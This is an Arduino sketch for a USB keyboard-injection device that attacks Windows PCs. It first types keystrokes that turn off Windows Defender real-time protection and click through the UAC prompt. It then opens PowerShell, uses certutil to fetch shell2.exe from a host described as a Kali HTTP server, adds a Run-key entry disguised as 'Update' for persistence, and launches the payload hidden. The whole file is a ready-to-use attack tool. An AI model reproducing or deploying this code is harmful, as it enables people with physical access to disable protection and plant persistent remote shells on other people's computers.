#include <Arduino.h>
#include <FS.h>
#include "USB.h"
#include "USBHIDKeyboard.h"

// 0 = US QWERTY
// 1 = French AZERTY Legacy (Windows default fr-FR)
// 2 = French AZERTY Standard (AFNOR NF Z71-300)
#ifndef TARGET_LAYOUT
#define TARGET_LAYOUT 1
#endif

USBHIDKeyboard Keyboard;

void setup() {
#if TARGET_LAYOUT == 0
  Keyboard.begin();                       // US QWERTY (original working)
#elif TARGET_LAYOUT == 1
  Keyboard.begin(KeyboardLayout_fr_FR);   // French AZERTY Legacy (original working)
#elif TARGET_LAYOUT == 2
  Keyboard.begin(KeyboardLayout_fr_FR);   // French AZERTY Standard (base AZERTY map)
#endif

  USB.begin();
  delay(2000);

  // --- PHASE 1: Disable Real-Time Protection & Handle UAC ---

  // 1. Open Run Dialog
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(300);
  Keyboard.releaseAll();
  delay(1000);

  // 2. Type path to Threat Settings
  Keyboard.print("windowsdefender://threatsettings/");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  delay(5000);

  // 3. Press Space to disable Real-time protection
  Keyboard.press(KEY_SPACE);
  delay(300);
  Keyboard.releaseAll();
  delay(1000);

  // 4. Navigate UAC Prompt
  Keyboard.press(KEY_LEFT_ALT);
  Keyboard.press(KEY_TAB);
  delay(100);
  Keyboard.release(KEY_TAB);
  delay(100);

  Keyboard.press(KEY_LEFT_ARROW);
  delay(100);
  Keyboard.release(KEY_LEFT_ARROW);
  delay(100);

  Keyboard.press(KEY_LEFT_ARROW);
  delay(100);
  Keyboard.release(KEY_LEFT_ARROW);

  Keyboard.release(KEY_LEFT_ALT);
  delay(100);

  Keyboard.press(KEY_LEFT_ARROW);
  delay(100);
  Keyboard.release(KEY_LEFT_ARROW);
  delay(100);

  Keyboard.press(KEY_RETURN);
  delay(300);
  Keyboard.release(KEY_RETURN);
  delay(2000);

  // 5. Close Windows Defender Settings window
  Keyboard.press(KEY_LEFT_ALT);
  Keyboard.press(KEY_F4);
  delay(100);
  Keyboard.releaseAll();
  delay(1000);

  // --- PHASE 2: Execute Payload + Persistence ---

  // 1. Open Run dialog: Win + R
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  delay(300);
  Keyboard.releaseAll();
  delay(600);

  // 2. Open PowerShell via Run
  Keyboard.print("powershell");
  delay(300);
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  delay(2000);

  // 3. Download shell2.exe from Kali HTTP server
  // Trailing space commits dead-key '"' on French layouts
  Keyboard.print("certutil -urlcache -split -f http://172.16.0.4:8000/shell2.exe \"$env:APPDATA\\Microsoft\\shell2.exe\" ");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  delay(4000);

  // 4. Update Run key to point to shell2.exe
  Keyboard.print("Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name 'Update' -Value \"$env:APPDATA\\Microsoft\\shell2.exe\" ");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  delay(500);

  // 5. Kill old shell process if running
  Keyboard.print("Stop-Process -Name shell -Force -ErrorAction SilentlyContinue");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  delay(500);

  // 6. Launch detached hidden shell2.exe now
  Keyboard.print("Start-Process \"$env:APPDATA\\Microsoft\\shell2.exe\" -WindowStyle Hidden");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
  delay(600);

  // 7. Close the visible PowerShell window cleanly
  Keyboard.press(KEY_LEFT_ALT);
  Keyboard.press(KEY_F4);
  delay(100);
  Keyboard.releaseAll();
}

void loop() {}
